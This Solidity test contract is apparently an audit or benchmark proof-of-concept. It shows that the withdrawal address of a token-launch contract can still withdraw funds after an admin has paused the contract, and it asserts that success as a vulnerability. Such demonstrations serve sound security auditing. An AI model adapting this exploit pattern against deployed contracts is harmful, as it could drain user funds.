// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_607_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setupFinalizedGroup();
        _participate();
        _completeGroup();
        _pause();

        uint256 amount = launch.getWithdrawableAmountByCurrency(address(currency));
        assertGt(amount, 0, "no withdrawable amount");

        bytes memory data = abi.encodeWithSelector(Launch.withdraw.selector, address(currency), amount);
        vm.prank(testWithdrawalAddress);
        (bool ok,) = address(launch).call(data);
        assertTrue(ok, "withdraw while paused should succeed (vulnerability)");
    }

    function _setupFinalizedGroup() private {
        CurrencyConfig memory cc = CurrencyConfig({tokenPriceBps: 1 * 10 ** currency.decimals(), isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: true,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            minTokenAmountPerUser: 500 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 3000 * 10 ** launch.tokenDecimals(),
            status: LaunchGroupStatus.ACTIVE
        });
        vm.startPrank(manager);
        launch.createLaunchGroup(testLaunchGroupId, address(currency), cc, settings);
        vm.stopPrank();
    }

    function _participate() private {
        ParticipationRequest memory req = _createParticipationRequest();
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user1);
        currency.approve(address(launch), _getCurrencyAmount(req.launchGroupId, req.currency, req.tokenAmount));
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _completeGroup() private {
        vm.startPrank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);
        vm.stopPrank();
    }

    function _pause() private {
        vm.startPrank(admin.addr);
        launch.pause();
        vm.stopPrank();
    }
}
